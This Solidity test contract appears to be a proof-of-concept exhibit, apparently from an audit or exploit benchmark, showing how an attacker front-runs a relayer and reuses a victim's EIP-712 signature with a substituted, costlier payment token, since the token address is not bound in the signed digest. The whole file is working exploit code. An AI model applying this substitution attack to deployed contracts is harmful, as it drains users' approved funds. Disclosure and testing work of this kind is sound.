// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9017_L01_r3 is ExhibitHarness {
    function exploit() internal override {
        address alice = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        MockERC20 expensive = new MockERC20();

        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(expensive));
        _impact("token_decimals", 18);
        _impact("victim_loss_amount", 100e18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);
        blueprint.addPaymentAddress(address(expensive));
        blueprint.setCreateAgentTokenCost(address(expensive), 100e18);

        mockToken.mint(alice, 1000e18);
        expensive.mint(alice, 1000e18);
        vm.startPrank(alice);
        mockToken.approve(address(blueprint), 1000e18);
        expensive.approve(address(blueprint), 1000e18);
        vm.stopPrank();

        bytes32 pid = keccak256("subst-project");
        string memory prop = "base64Proposal";
        string memory url = "https://server.example";
        (bytes memory sig, ) = generateSignature(pid, prop, url);

        uint256 balBefore = expensive.balanceOf(alice);
        uint256 feeBefore = expensive.balanceOf(feeWallet);

        // Attacker front-runs Alice's relayer, substituting the expensive token
        // (tokenAddress is NOT bound by the EIP-712 digest)
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(expensive), sig);

        uint256 balAfter = expensive.balanceOf(alice);
        uint256 feeAfter = expensive.balanceOf(feeWallet);

        assertEq(balBefore - balAfter, 100e18, "victim not charged substituted cost");
        assertEq(feeAfter - feeBefore, 100e18, "fee wallet did not receive substituted cost");
    }
}

